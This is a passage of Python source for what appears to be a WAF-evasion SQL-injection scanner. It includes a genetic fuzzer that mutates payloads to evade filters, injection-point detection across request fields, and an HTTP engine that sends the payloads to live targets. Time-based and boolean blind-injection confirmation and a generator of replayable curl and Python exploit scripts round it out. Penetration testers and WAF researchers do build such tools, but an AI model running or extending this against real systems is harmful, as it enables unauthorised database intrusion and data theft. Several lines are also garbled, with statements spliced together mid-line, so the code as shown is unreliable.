        d = asdict(self); d['ast'] = asdict(self.ast); return d


class Evaluator:
    def __init__(self, waf: WAFProfile, analyzer: Optional[ASTAnalyzer] = None,
                 bypass_threshold: int = 30):
        self.waf = waf
        self.analyzer = analyzer or ASTAnalyzer()
        self.bypass_threshold = bypass_threshold

    def evaluate(self, payload: str, label: str = '') -> BypassResult:
        blocked, hits, score = self.waf.inspect(payload)
        ast = self.analyzer.analyze(payload)
        is_bypass = (not blocked) and ast.threat_score >= self.bypass_threshold
        return BypassResult(label=label, payload=payload, waf_name=self.waf.name,
                            waf_blocked=blocked, waf_hits=hits, waf_score=score,
                            ast=ast, is_bypass=is_bypass)

    def evaluate_many(self, recipes: Iterable[Recipe]) -> List[BypassResult]:
        return [self.evaluate(r.payload, r.label) for r in recipes]


# ============================================================
# 8. Genetic Fuzzer
# ============================================================
class GeneticFuzzer:
    def __init__(self, base_payload: str, evaluator: Evaluator,
                 generator: Optional[PayloadGenerator] = None,
                 population: int = 30, generations: int = 25,
                 max_depth: int = 4, elite: int = 5,
                 mutation_rate: float = 0.3):
        self.base = base_payload
        self.eval = evaluator
        self.gen = generator or PayloadGenerator()
        self.population = population; self.generations = generations
        self.max_depth = max_depth; self.elite = elite
        self.mutation_rate = mutation_rate
        self.ops = list(self.gen.all_ops)

    def _random_genome(self):
        depth = random.randint(1, self.max_depth)
        return random.sample(self.ops, k=min(depth, len(self.ops)))

    def _fitness(self, genome):
        recipe = self.gen.chain(self.base, genome)
        result = self.eval.evaluate(recipe.payload, recipe.label)
        score = result.ast.threat_score
        if result.waf_blocked: score -= 30 + len(result.waf_hits) * 2
        if not result.ast.parseable: score -= 25
        score -= len(genome) * 0.5
        return score, result

    def _crossover(self, a, b):
        if not a: return list(b)
        if not b: return list(a)
        ca = random.randint(1, len(a)); cb = random.randint(0, len(b))
        child = a[:ca] + b[cb:]
        seen, out = set(), []
        for op in child:
            if op not in seen: seen.add(op); out.append(op)
        return out[:self.max_depth] or [random.choice(self.ops)]

    def _mutate(self, genome):
        g = list(genome)
        if random.random() < 0.5 and len(g) < self.max_depth:
            g.append(random.choice(self.ops))
        elif g:
            g[random.randrange(len(g))] = random.choice(self.ops)
        return g

    def run(self):
        pop = [self._random_genome() for _ in range(self.population)]
        history = []; seen, successes = set(), []
        for gen_id in range(self.generations):
            scored = [(*self._fitness(g), g) for g in pop]
            scored.sort(key=lambda x: x[0], reverse=True)
            history.append((gen_id, scored[0][0]))
            for fit, res, _ in scored[:self.elite]:
                if res.is_bypass and res.payload not in seen:
                    seen.add(res.payload); successes.append(res)
            log.info('gen=%-3d best=%6.1f bypass-found=%d',
                     gen_id, scored[0][0], len(successes))
            elites = [s[2] for s in scored[:self.elite]]
            new_pop = list(elites)
            while len(new_pop) < self.population:
                parents = random.sample(scored[:max(self.elite, 10)], 2)
                child = self._crossover(parents[0][2], parents[1][2])
                if random.random() < self.mutation_rate:
                    child = self._mutate(child)
                new_pop.append(child)
            pop = new_pop
        return successes, {'history': history}


# ============================================================
# 9. Raw HTTP Request Parser  (sqlmap -r)
# ============================================================
INJECT_MARKER = '*'


@dataclass
class HTTPRequest:
    method: str
    url: str
    scheme: str
    host: str
    port: int
    path: str
    headers: Dict[str, str]
    cookies: Dict[str, str]
    body: str
    raw: str = ''

    def clone(self) -> 'HTTPRequest':
        return HTTPRequest(method=self.method, url=self.url, scheme=self.scheme,
                           host=self.host, port=self.port, path=self.path,
                           headers=dict(self.headers), cookies=dict(self.cookies),
                           body=self.body, raw=self.raw)


class RawRequestParser:
    @staticmethod
    def parse(text: str, force_ssl: bool = False) -> HTTPRequest:
        text = text.replace('\r\n', '\n').lstrip()
        head, _, body = text.partition('\n\n')
        lines = head.split('\n')
        if not lines: raise ValueError('empty request')
        parts = lines[0].strip().split()
        if len(parts) < 2: raise ValueError(f'bad request line: {lines[0]!r}')
        method, path = parts[0].upper(), parts[1]
        headers = {}
        for line in lines[1:]:
            if ':' not in line: continue
            k, v = line.split(':', 1); headers[k.strip()] = v.strip()
        host_hdr = headers.get('Host', 'localhost')
        if ':' in host_hdr:
            host, port_s = host_hdr.split(':', 1); port = int(port_s)
        else:
            host = host_hdr; port = 443 if force_ssl else 80
        scheme = 'https' if force_ssl or port == 443 else 'http'
        cookies = {}
        if 'Cookie' in headers:
            for kv in headers['Cookie'].split(';'):
                if '=' in kv:
                    k, v = kv.split('=', 1); cookies[k.strip()] = v.strip()
        url = f'{scheme}://{host_hdr}{path}'
        return HTTPRequest(method=method, url=url, scheme=scheme, host=host, port=port,
                           path=path, headers=headers, cookies=cookies, body=body, raw=text)

    @staticmethod
    def from_file(path: str, force_ssl: bool = False) -> HTTPRequest:
        with open(path, 'r', encoding='utf-8', errors='replace') as f:
            return RawRequestParser.parse(f.read(), force_ssl=force_ssl)


# ============================================================
# 10. Injection Point Detector
# ==========================
@dataclass
class InjectionPoint:
    location: str
    name: str
    original: str
    container_path: Optional[str] = None
    context: Optional[InjectionContext] = None    # P1-3 注入

    def __str__(self):
        suffix = f' ({self.context.type})' if self.context else ''
        if self.container_path:
            return f'{self.location}:{self.name}#{self.container_path}{suffix}'
        return f'{self.location}:{self.name}{suffix}'


class InjectionPointDetector:
    SKIP_HEADERS_BASE = {'host', 'content-length', 'content-type', 'connection',
                         'accept-encoding', 'accept', 'cache-control', 'pragma',
                         'upgrade-insecure-requests'}
    LEVEL_HEADERS = {1: set(), 2: {'cookie'},
                     3: {'cookie', 'user-agent', 'referer', 'x-forwarded-for'}}

    def __init__(self, level: int = 1, only: Optional[List[str]] = None,
                 skip: Optional[List[str]] = None,
                 profiler: Optional[ContextProfiler] = None):
        self.level = max(1, min(3, level))
        self.only = set(only) if only else None
        self.skip = set(skip) if skip else set()
        self.profiler = profiler or ContextProfiler()

    def detect(self, req: HTTPRequest) -> List[InjectionPoint]:
        points = self._marker_points(req) or self._auto_points(req)
        # 给每个点附加上下文画像
        for p in points:
            p.context = self.profiler.profile(p.original, p.name)
        return points

    def _allow(self, name: str) -> bool:
        if self.only and name not in self.only: return False
        if name in self.skip: return False
        return True

    def _auto_points(self, req: HTTPRequest) -> List[InjectionPoint]:
        points: List[InjectionPoint] = []
        path, _, qs = req.path.partition('?')
        if qs:
            for k, vs in urllib.parse.parse_qs(qs, keep_blank_values=True).items():
                if self._allow(k):
                    points.append(InjectionPoint('url-query', k, vs[0]))
        if req.body:
            ct = req.headers.get('Content-Type', '').lower()
            if 'application/json' in ct:
                try:
                    obj = json.loads(req.body)
                    points.extend(self._json_points(obj))
                except Exception as e:
                    log.warning('failed to parse JSON body: %s', e)
            else:
                for k, vs in urllib.parse.parse_qs(req.body, keep_blank_values=True).items():
                    if self._allow(k):
                        points.append(InjectionPoint('body-form', k, vs[0]))
        if self.level >= 2:
            for k, v in req.cookies.items():
                if self._allow(k):
                    points.append(InjectionPoint('cookie', k, v))
        wanted = self.LEVEL_HEADERS.get(self.level, set())
        for k, v in req.headers.items():
            kl = k.lower()
            if kl in self.SKIP_HEADERS_BASE or kl == 'cookie': continue
            if kl in wanted and self._allow(k):
                points.append(InjectionPoint('header', k, v))
        return points

    def _marker_points(self, req: HTTPRequest) -> List[InjectionPoint]:
        out: List[InjectionPoint] = []
        if INJECT_MARKER in req.path:
            path, _, qs = req.path.partition('?')
            if INJECT_MARKER in qs:
                for k, v in urllib.parse.parse_qsl(qs, keep_blank_values=True):
                    if INJECT_MARKER in v:
                        out.append(InjectionPoint('url-query', k,
                                                  v.replace(INJECT_MARKER, '')))
            elif INJECT_MARKER in path:
                out.append(InjectionPoint('path', '', path.replace(INJECT_MARKER, '')))
        if req.body and INJECT_MARKER in req.body:
            ct = req.headers.get('Content-Type', '').lower()
            if 'application/json' in   obj = json.loads(req.body)
                    for p, v in self._walk_json(obj):
                        if isinstance(v, str) and INJECT_MARKER in v:
                            out.append(InjectionPoint(
                                'body-json', p.split('.')[-1] or p,
                                v.replace(INJECT_MARKER, ''), p))
                except Exception: pass
            else:
                for k, v in urllib.parse.parse_qsl(req.body, keep_blank_values=True):
                    if INJECT_MARKER in v:
                        out.append(InjectionPoint('body-form', k,
                                                  v.replace(INJECT_MARKER, '')))
        for k, v in req.cookies.items():
            if INJECT_MARKER in v:
                out.append(InjectionPoint('cookie', k, v.replace(INJECT_MARKER, '')))
        for k, v in req.headers.items():
            if k.lower() == 'cookie': continue
            if INJECT_MARKER i(InjectionPoint('header', k, v.replace(INJECT_MARKER, '')))
        return out

    def _json_points(self, obj) -> List[InjectionPoint]:
        out = []
        for path, val in self._walk_json(obj):
            if isinstance(val, (str, int, float)):
                name = path.split('.')[-1] or path
                if self._allow(name):
                    out.append(InjectionPoint('body-json', name, str(val), path))
        return out

    def _walk_json(self, obj, prefix=''):
        if isinstance(obj, dict):
            for k, v in obj.items():
                p = f'{prefix}.{k}' if prefix else k
                if isinstance(v, (dict, list)): yield from self._walk_json(v, p)
                else: yield p, v
        elif isinstance(obj, list):
            for i, v in enumerate(obj):
                p = f'{prefix}[{i}]'
                if isinstance(v, (dict, list)): yield from self._walk_json(v, p)
                else: yield p, v


# ============================================================
# 11. Request Mutator
# ============================================================
class RequestMutator:
    @staticmethod
    def apply(req: HTTPRequest, point: InjectionPoint, payload: str) -> HTTPRequest:
        new = req.clone()
        if point.location == 'url-query':
            path, _, qs = new.path.partition('?')
            pairs = urllib.parse.parse_qsl(qs, keep_blank_values=True)
            new.path = path + '?' + urllib.parse.urlencode(
                [(k, payload if k == point.name else v) for k, v in pairs],
                safe='*/():,')
            new.url = f'{new.scheme}://{new.headers.get("Host", new.host)}{new.path}'
        elif point.location == 'path':
            new.path = payload
            new.url = f'{new.scheme}://{new.headers.get("Host", new.host)}{new.path}'
        elif point.location == 'body-form':
            pairs = urllib.parse.parse_qsl(new.body, keep_blank_values=True)
            new.body = urllib.parse.urlencode(
                [(k, payload if k == point.name else v) for k, v in pairs],
                safe='*/():,')
        elif point.location == 'body-json':
            try:
                obj = json.loads(new.body)
                RequestMutator._set_json(obj, point.container_path, payload)
                new.body = json.dumps(obj, ensure_ascii=False)
            except Exception as e:
                log.error('json mutate failed: %s', e)
        elif point.location == 'cookie':
            new.cookies[point.name] = payload
            new.headers['Cookie'] = '; '.join(f'{k}={v}' for k, v in new.cookies.items())
        elif point.location == 'header':
            new.headers[point.name] = payload
        return new

    @staticmethod
    def _set_json(obj, path: str, value):
        if not path: return
        tokens = re.findall(r'[^.\[\]]+|\[\d+\]', path)
        cur = obj
        for tok in tokens[:-1]:
            cur = cur[int(tok[1:-1])] if tok.startswith('[') else cur[tok]
        last = tokens[-1]
        if last.startswith('['): cur[int(last[1:-1])] = value
        else: cur[last] = value


# ============================================================
# 12. ==== UPGRADE [P0-4]: Statistical Timing Detector ====
# ============================================================
class TimingDetector:
    """
    用统计检验判定时间盲注, 替代固定阈值 (baseline*1.5+800)。
    无 scipy 时降级到自实现的 Mann-Whitney U 排序检验。
    """
    def __init__(self, baseline_samples: int = 8):
        self.baseline_samples_n = baseline_samples
        self.baseline: List[float] = []

    def calibrate(self, send_fn: Callable[[], float]):
        self.baseline.clear()
        for _ in range(self.baseline_samples_n):
            try:
                t = send_fn()
                if t > 0: self.baseline.append(t)
            except Exception as e:
                log.debug('calibrate sample failed: %s', e)
        if self.baseline:
            log.info('[*] timing baseline: median=%.0fms p95=%.0fms n=%d',
                     statistics.median(self.baseline),
                     sorted(self.baseline)[int(len(self.baseline) * 0.95) - 1] if len(self.baseline) > 1 else self.baseline[0],
                     len(self.baseline))

    def is_significantly_slow(self, samples: List[float],
                              expected_delay_ms: float = 2000,
                              alpha: float = 0.01) -> Tuple[bool, float, float]:
        """
        返回 (is_slow, median_diff_ms, p_value)
        """
        if not samples or not self.baseline:
            return False, 0.0, 1.0
        diff = statistics.median(samples) - statistics.median(self.baseline)
        p = self._u_test(samples, self.baseline)
        # 显著延时: p 值显著 + 中位数差 ≥ 期望延时 70%
        is_slow = p < alpha and diff >= expected_delay_ms * 0.7
        return is_slow, diff, p

    @staticmethod
    def _u_test(a: List[float], b: List[float]) -> float:
        """Mann-Whitney U test 简化版, 返回近似 p 值 (单尾)"""
        if HAS_SCIPY:
            try:
                _, p = scipy_stats.mannwhitneyu(a, b, alternative='greater')
                return p
            except Exception:
                pass
        # 降级实现
        na, nb = len(a), len(b)
        if na < 3 or nb < 3: return 1.0
        combined = [(v, 0) for v in a] + [(v, 1) for v in b]
        combined.sort(key=lambda x: x[0])
        # 求秩
        ranks = [0.0] * len(combined)
        i = 0
        while i < len(combined):
            j = i
            while j + 1 < len(combined) and combined[j + 1][0] == combined[i][0]:
                j += 1
            avg_rank = (i + j) / 2 + 1
            for k in range(i, j + 1):
                ranks[k] = avg_rank
            i = j + 1
        ra = sum(r for r, (_, g) in zip(ranks, combined) if g == 0)
        u_a = ra - na * (na + 1) / 2
        # 正态近似
        mu = na * nb / 2
        sigma = math.sqrt(na * nb * (na + nb + 1) / 12)
        if sigma == 0: return 1.0
        z = (u_a - mu) / sigma
        # 单尾上分位 (a 比 b 大): p = 1 - Phi(z)
        p = 0.5 * (1 - math.erf(z / math.sqrt(2)))
        return max(min(p, 1.0), 0.0)


# ============================================================
# 13. HTTP Engine
# ============================================================
@dataclass
class HTTPProbeResult:
    payload: str
    status: int
    elapsed_ms: float
    length: int
    body: str = ''
    error_signatures: List[str] = field(default_factory=list)
    suspected_injection: bool = False
    suspected_bypass: bool = False
    note: str = ''


class HTTPEngine:
    DB_ERR_PATTERNS = [
        r'you have an error in your sql syntax', r'warning:\s*mysql',
        r'unclosed quotation mark', r'quoted string not properly terminated',
        r'sql server.*error', r'pg_query.*failed', r'ORA-\d{5}',
        r'syntax error at or near', r'sqlite3?\.OperationalError',
        r'mysql_fetch', r'PostgreSQL.*ERROR',
    ]
    WAF_BLOCKED_STATUS = {403, 406, 419, 429, 444, 503}

    def __init__(self, proxy=None, timeout=15.0, verify_ssl=False,
                 rate_limit=0.0, random_agent=False, threads=1):
        if not HAS_REQUESTS: raise RuntimeError('需要 pip install requests')
        self.timeout = timeout; self.verify_ssl = verify_ssl
        self.rate_limit = rate_limit; self.random_agent = random_agent
        self.threads = max(1, threads)
        self.session = requests.Session(); self.session.verify = verify_ssl
        if proxy: self.session.proxies = {'http': proxy, 'https': proxy}
        adapter = HTTPAdapter(pool_connections=threads, pool_maxsize=threads * 2)
        self.session.mount('http://', adapter); self.session.mount('https://', adapter)
        self._err_rxs = [re.compile(p, re.IGNORECASE) for p in self.DB_ERR_PATTERNS]
        import threading; self._lock = threading.Lock(); self._last_send = 0.0
        self.baseline_time: Optional[float] = None
        self.baseline_len: Optional[int] = None
        # ==== UPGRADE [P0-4] ====
        self.timing = TimingDetector()

    def _rate(self):
        if not self.rate_limit: return
        with self._lock:
            wait = self.rate_limit - (time.time() - self._last_send)
            if wait > 0: time.sleep(wait)
            self._last_send = time.time()

    def send(self, req: HTTPRequest) -> Tuple[int, float, int, str]:
        self._rate()
        headers = dict(req.headers); headers.pop('Content-Length', None)
        if self.random_agent: headers['User-Agent'] = random.choice(USER_AGENTS)
        t0 = time.perf_counter()
        try:
            resp = self.session.request(method=req.method, url=req.url,
                                        headers=headers, data=req.body or None,
                                        timeout=self.timeout, allow_redirects=False)
            elapsed = (time.perf_counter() - t0) * 1000
            return resp.status_code, elapsed, len(resp.content), resp.text
        except requests.RequestException as e:
            return -1, (time.perf_counter() - t0) * 1000, 0, f'__EXC__:{e}'

    def calibrate(self, req: HTTPRequest, samples: int = 5):
        times, lens = [], []
        for _ in range(samples):
            s, t, l, _ = self.send(req)
            if s != -1:
                times.append(t); lens.append(l)
        if times:
            self.baseline_time = statistics.median(times)
            self.baseline_len = int(statistics.median(lens))
            self.timing.baseline = list(times)
            log.info('[*] response baseline: t=%.0fms len=%d',
                     self.baseline_time, self.baseline_len)

    def probe(self, req: HTTPRequest, payload: str,
              capture_body: bool = False) -> HTTPProbeResult:
        status, elapsed, length, body = self.send(req)
        if status == -1:
            return HTTPProbeResult(payload, status, elapsed, length, '',
                                   note=body)
        sigs = [rx.pattern for rx in self._err_rxs if rx.search(body)]
        len_diff = (self.baseline_len and
                    abs(length - self.baseline_len) > max(50, self.baseline_len * 0.3))
        # 单点时延先粗判, 后续 confirm 阶段做严格统计
        slow_naive = (self.baseline_time and elapsed > self.baseline_time * 1.5 + 800)
        suspected = bool(sigs) or status >= 500 or slow_naive
        note = f'len-diff={length}' if len_diff else ''
        suspected_bypass = suspected and status not in self.WAF_BLOCKED_STATUS
        return HTTPProbeResult(
            payload=payload, status=status, elapsed_ms=elapsed, length=length,
            body=body if capture_body else '',
            error_signatures=sigs, suspected_injection=suspected,
            suspected_bypass=suspected_bypass, note=note)


# ============================================================
# 14. ==== UPGRADE [P1-6]: Boolean-based Differential Probe ====
# ============================================================
@dataclass
class BooleanProbeResult:
    injectable: bool
    similarity: float
    true_status: int
    false_status: int
    note: str = ''


class BooleanProbe:
    """
    布尔盲注差分检测: 发送 true/false 两组 payload, 对比响应相似度。
    相似度低 → 注入有效。
    """
    def __init__(self, http: HTTPEngine, similarity_threshold: float = 0.95,
                 repeats: int = 2):
        self.http = http
        self.threshold = similarity_threshold
        self.repeats = repeats

    def is_injectable(self, req: HTTPRequest, point: InjectionPoint,
                      true_payload: str, false_payload: str) -> BooleanProbeResult:
        true_status, false_status = -1, -1
        true_bodies, false_bodies = [], []
        for _ in range(self.repeats):
            tr = RequestMutator.apply(req, point, true_payload)
            fr = RequestMutator.apply(req, point, false_payload)
            ts, _, _, tb = self.http.send(tr)
            fs, _, _, fb = self.http.send(fr)
            true_status, false_status = ts, fs
            if ts != -1 and fs != -1:
                true_bodies.append(tb); false_bodies.append(fb)
        if not true_bodies or not false_bodies:
            return BooleanProbeResult(False, 0.0, true_status, false_status,
                                      note='request failed')
        # 取 true 组内部相似度 vs true-vs-false 相似度
        intra_true = self._sim(true_bodies[0], true_bodies[-1]) if len(true_bodies) > 1 else 1.0
        cross = self._sim(true_bodies[0], false_bodies[0])
        # 内部相似度高 (页面稳定) 且跨组差异大 → 注入
        injectable = (intra_true > 0.97) and (cross < self.threshold)
        return BooleanProbeResult(
            injectable=injectable, similarity=cross,
            true_status=true_status, false_status=false_status,
            note=f'intra={intra_true:.3f} cross={cross:.3f}')

    @staticmethod
    def _sim(a: str, b: str, max_len: int = 8000) -> float:
        return difflib.SequenceMatcher(None, a[:max_len], b[:max_len]).ratio()


# ============================================================
# 15. ==== UPGRADE [P0-12]: Confirmation Strategy ====
# ==========
@dataclass
class ConfirmationResult:
    confirmed: bool
    repeats: int
    consistent: bool
    control_clean: bool
    timing_significant: Optional[bool] = None
    timing_p_value: Optional[float] = None
    timing_diff_ms: Optional[float] = None
    note: str = ''


class Confirmer:
    """
    误报压制三件套:
      1. 重发 N 次, 必须次次命中
      2. 用无害对照 payload 做 baseline, 排除"页面本身就报错"
      3. 时间盲注用 TimingDetector 统计检验
    """
    def __init__(self, http: HTTPEngine, repeats: int = 3,
                 require_consistent: bool = True,
                 require_control_clean: bool = True):
        self.http = http
        self.repeats = repeats
        self.require_consistent = require_consistent
        self.require_control_clean = require_control_clean

    def confirm(self, req: HTTPRequest, point: InjectionPoint,
                payload: str, expected_delay_ms: float = 0) -> ConfirmationResult:
        # 1. 重发候选
        candidate_times = []
        candidate_results = []
        for _ in range(self.repeats):
            mutated = RequestMutator.apply(req, point, payload)
            r = self.http.probe(mutated, payload)
            candidate_results.append(r)
            if r.elapsed_ms > 0:
                candidate_times.append(r.elapsed_ms)

        consistent = all(r.suspected_injection for r in candidate_results) \
                     if self.require_consistent else \
                     any(r.suspected_injection for r in candidate_results)

        # 2. 对照组: 用无害字符串
        control_clean = True
        if self.require_control_clean:
            control_payload = re.sub(r'[^a-zA-Z0-9]', '', payload)[:6] or 'abc123'
            control_req = RequestMutator.apply(req, point, control_payload)
            cr = self.http.probe(control_req, control_payload)
            if cr.suspected_injection:
                control_clean = False

        # 3. 时延统计 (仅当期望有延时且采集到样本)
        timing_sig, timing_p, timing_diff = None, None, None
        if expected_delay_ms > 0 and len(candidate_times) >= 3:
            timing_sig, timing_diff, timing_p = self.http.timing.is_significantly_slow(
                candidate_times, expected_delay_ms=expected_delay_ms)
            # 期望延时存在时, 必须统计显著
            if not timing_sig:
                consistent = False

        confirmed = consistent and control_clean
        note_parts = []
        if not consistent: note_parts.append('inconsistent')
        if not control_clean: note_parts.append('control-also-flagged')
        if timing_p is not None:
            note_parts.append(f'p={timing_p:.4f} dt={timing_diff:.0f}ms')
        return ConfirmationResult(
            confirmed=confirmed, repeats=self.repeats,
            consistent=consistent, control_clean=control_clean,
            timing_significant=timing_sig, timing_p_value=timing_p,
            timing_diff_ms=timing_diff, note='; '.join(note_parts) or 'ok')


def looks_like_time_based(payload: str) -> Optional[float]:
    """从 payload 反推期望延时 (ms), None 表示不是时间盲注"""
    m = re.search(r'\bSLEEP\((\d+(?:\.\d+)?)\)', payload, re.IGNORECASE)
    if m: return float(m.group(1)) * 1000
    m = re.search(r'\bPG_SLEEP\((\d+(?:\.\d+)?)\)', payload, re.IGNORECASE)
    if m: return float(m.group(1)) * 1000
    m = re.search(r"WAITFOR\s+DELAY\s+'0:0:(\d+)'", payload, re.IGNORECASE)
    if m: return int(m.group(1)) * 1000
    if re.search(r'\bBENCHMARK\(', payload, re.IGNORECASE): return 1500
    return None


# ============================================================
# 16. ==== UPGRADE [P0-10]: Artifact Generator ====
# ============================================================
class ArtifactGenerator:
    """为每个成功 bypass 生成可重放产物"""

    @staticmethod
    def to_curl(req: HTTPRequest) -> str:
        parts = ['curl', '-i', '-k', f'-X {req.method}']
        for k, v in req.headers.items():
            if k.lower() == 'content-length': continue
            parts.append(f"  -H {ArtifactGenerator._sh_quote(f'{k}: {v}')}")
        if req.body:
            parts.append(f"  --data-raw {ArtifactGenerator._sh_quote(req.body)}")
        parts.append(f"  {ArtifactGenerator._sh_quote(req.url)}")
        return ' \\\n'.join(parts)

    @staticmethod
    def to_burp_raw(req: HTTPRequest) -> str:
        lines = [f'{req.method} {req.path} HTTP/1.1']
        if 'Host' not in req.headers:
            lines.append(f'Host: {req.host}')
        for k, v in req.headers.items():
            if k.lower() == 'content-length': continue
            lines.append(f'{k}: {v}')
        if req.body:
            lines.append(f'Content-Length: {len(req.body.encode())}')
        lines.append('')
        if req.body: lines.append(req.body)
        return '\r\n'.join(lines)

    @staticmethod
    def to_python_repro(req: HTTPRequest, label: str = '', payload: str = '') -> str:
        return f'''#!/usr/bin/env python3
"""Auto-generated bypass reproduction
Label: {label}
Payload (decoded form may differ): {payload[:200]}
"""
import requests, urllib3
urllib3.disable_warnings()

resp = requests.request(
    method={req.method!r},
    url={req.url!r},
    headers={dict(req.headers)!r},
    data={req.body!r if req.body else None},
    verify=False, allow_redirects=False, timeout=15,
)
print(f"status={{resp.status_code}}  len={{len(resp.content)}}  elapsed={{resp.elapsed.total_seconds()*1000:.0f}}ms")
print("---- response (first 500 chars) ----")
print(resp.text[:500])
'''

    @staticmethod
    def write_all(out_dir: str, idx: int, req: HTTPRequest,
                  label: str, payload: str):
        os.makedirs(out_dir, exist_ok=True)
        prefix = os.path.join(out_dir, f'bypass_{idx:03d}_{re.sub(r"[^a-zA-Z0-9_+]", "_", label)[:60]}')
        with open(prefix + '.sh', 'w') as f: f.write(ArtifactGenerator.to_curl(req) + '\n')
        with open(prefix + '.req', 'w') as f: f.write(ArtifactGenerator.to_burp_raw(req))
        with open(prefix + '.py', 'w') as f: f.write(ArtifactGenerator.to_python_repro(req, label, payload))
        try:
            os.chmod(prefix + '.sh', 0o755); os.chmod(prefix + '.py', 0o755)
        except Exception: pass

    @staticmethod
    def _sh_quote(s: str) -> str:
        if not s: return "''"
        if all(c not in s for c in " \t\n'\"\\$`!*?[]{}|&;()<>"):
            return s
        return "'" + s.replace("'", "'\"'\"'") + "'"


# ============================================================
# 17. Scan Engine (集成所有升级)
# ============================================================
@dataclass
class FinalResult:
    point: str
    label: str
    payload: str
    local: BypassResult
    http: Optional[HTTPProbeResult] = None
    confirmation: Optional[ConfirmationResult] = None      # P0-12
    boolean_probe: Optional[BooleanProbeResult] = None     # P1-6

    def to_dict(self) -> Dict:
        return {
            'point': self.point, 'label': self.label, 'payload': self.payload,
            'local': self.local.to_dict(),
            'http': asdict(self.http) if self.http else None,
            'confirmation': asdict(self.confirmation) if self.confirmation else None,
            'boolean_probe': asdict(self.boolean_probe) if self.boolean_probe else None,
        }


class ScanEngine:
    def __init__(self, request: HTTPRequest, evaluator: Evaluator,
                 generator: PayloadGenerator,
                 detector: InjectionPointDetector,
                 http_engine: Optional[HTTPEngine] = None,
                 send_blocked: bool = False, threads: int = 1,
                 # ==== upgrades ====
                 enable_confirm: bool = True, confirm_repeats: int = 3,
                 enable_boolean: bool = True,
                 use_context_payloads: bool = Trartifact_dir: Optional[str] = None):
        self.request = request; self.eval = evaluator
        self.gen = generator; self.detector = detector
        self.http = http_engine; self.send_blocked = send_blocked
        self.threads = threads
        self.enable_confirm = enable_confirm
        self.confirm_repeats = confirm_repeats
        self.enable_boolean = enable_boolean
        self.use_context_payloads = use_context_payloads
        self.artifact_dir = artifact_dir
        self.confirmer = (Confirmer(http_engine, repeats=confirm_repeats)
                          if (enable_confirm and http_engine) else None)
        self.bool_probe = (BooleanProbe(http_engine)
                           if (enable_boolean and http_engine) else None)

    def _gen_recipes(self, base_payloads: List[str],
                     tamper: Optional[List[str]]) -> List[Recipe]:
        recipes: List[Recipe] = []
        for base in base_payloads:
            if tamper:
                recipes.append(self.gen.chain(base, tamper))
            else:
                recipes.extend(self.gen.single(base))
        return recipes

    def run(self, base_payloads: Optional[List[str]] = None,
            tamper: Optional[List[str]] = None) -> List[FinalResult]:
        points = self.detector.detect(self.request)
        if not points:
            log.warning('no injection points detected'); return []
        log.info('[*] injection points (%d):', len(points))
        for p in points:
            log.info('    - %s = %r', p, p.original)

        if self.http:
            self.http.calibrate(self.request)
            self.http.timing.calibrate(
                lambda: self.http.send(self.request)[1])

        results: List[FinalResult] = []
        bypass_idx = 0
        for point in points:
            # ==== UPGRADE [P1-3]: 上下文相关 payload ====
            if self.use_context_payloads and point.context and not base_payloads:
                base_pls = build_context_payloads(point.context)
                log.info(f'[*] context={point.context.type}, '
                         f'using {len(base_pls)} context-aware payloads')
            else:
                base_pls = base_payloads or DEFAULT_PAYLOADS

            log.info(f'\n{C.CYAN}[*] testing {point}{C.RESET}')
            recipes = self._gen_recipes(base_pls, tamper)
            log.info(f'  generated {len(recipes)} variants')

            local_results = [(r, self.eval.evaluate(r.payload, r.label))
                             for r in recipes]

            # HTTP 探测
            http_results: Dict[str, HTTPProbeResult] = {}
            if self.http:
                to_send = [(r, lr) for r, lr in local_results
                           if (not lr.waf_blocked) or self.send_blocked]
                log.info(f'  sending {len(to_send)}/{len(local_results)} to remote')

                def task(item):
                    r, _ = item
                    mutated = RequestMutator.apply(self.request, point, r.payload)
                    return r.label, self.http.probe(mutated, r.payload)

                if self.threads > 1:
                    with cf.ThreadPoolExecutor(max_workers=self.threads) as ex:
                        for label, hr in ex.map(task, to_send):
                            http_results[label] = hr
                else:
                    for item in to_send:
                        label, hr = task(item)
                        http_results[label] = hr

            # 整合结果 + 确认 + 布尔探测 + 产物
            for r, lr in local_results:
                fr = FinalResult(point=str(point), label=r.label,
                                 payload=r.payload, local=lr,
                                 http=http_results.get(r.label))
                # 候选 bypass 走 confirmation
                is_candidate = (fr.http and fr.http.suspected_bypass) or fr.local.is_bypass
                if is_candidate and self.confirmer:
                    expected = looks_like_time_based(r.payload) or 0
                    fr.confirmation = self.confirmer.confirm(
                        self.request, point, r.payload, expected_delay_ms=expected)
                    log.info(f'  [confirm] {r.label[:40]} -> '
                             f'{"OK" if fr.confirmation.confirmed else "REJECT"} '
                             f'({fr.confirmation.note})')

                results.append(fr)
                self._print_one(fr)

                # 写产物
                if self.artifact_dir and fr.confirmation and fr.confirmation.confirmed:
                    bypass_idx += 1
                    mutated = RequestMutator.apply(self.request, point, r.payload)
                    ArtifactGenerator.write_all(
                        self.artifact_dir, bypass_idx, mutated,
                        f'{point.location}_{point.name}_{r.label}', r.payload)

            # 布尔盲注探测 (每个注入点跑一次)
            if self.bool_probe and point.context:
                log.info(f'  [boolean-probe] {point}')
                pairs = build_boolean_pairs(point.context)
                for true_p, false_p in pairs[:2]:
                    bp = self.bool_probe.is_injectable(self.request, point, true_p, false_p)
                    if bp.injectable:
                        log.info(f'  {C.RED}[BOOL-INJECTABLE]{C.RESET} '
                                 f'true={true_p[:30]} false={false_p[:30]} '
                                 f'sim={bp.similarity:.3f}')
                        # 单独记录
                        ast_dummy = ASTReport(threat_score=50, classification='sqli-mid')
                        local_dummy = BypassResult(
                            label='boolean-blind', payload=f'{true_p} || {false_p}',
                            waf_name=self.eval.waf.name, waf_blocked=False,
                            waf_hits=[], waf_score=0, ast=ast_dummy, is_bypass=True)
                        results.append(FinalResult(
                            point=str(point), label='boolean-blind',
                            payload=true_p, local=local_dummy,
                            boolean_probe=bp))
        return results

    @staticmethod
    def _print_one(fr: FinalResult):
        if fr.confirmation and fr.confirmation.confirmed:
            tag = f'{C.RED}{C.BOLD}[CONFIRMED]{C.RESET}'
        elif fr.http and fr.http.suspected_bypass:
            tag = f'{C.YELLOW}[HTTP-SUSPECT]{C.RESET}'
        elif fr.local.is_bypass:
            tag = f'{C.MAGENTA}[LOCAL-BYPASS]{C.RESET}'
        elif fr.local.waf_blocked:
            tag = f'{C.GREEN}[BLOCKED]{C.RESET}'
        else:
            tag = f'{C.GRAY}[BENIGN]{C.RESET}'
        line = f'{tag} {fr.label[:42]:<42} score={fr.local.ast.threat_score:>3}'
        if fr.http and fr.http.status != -1:
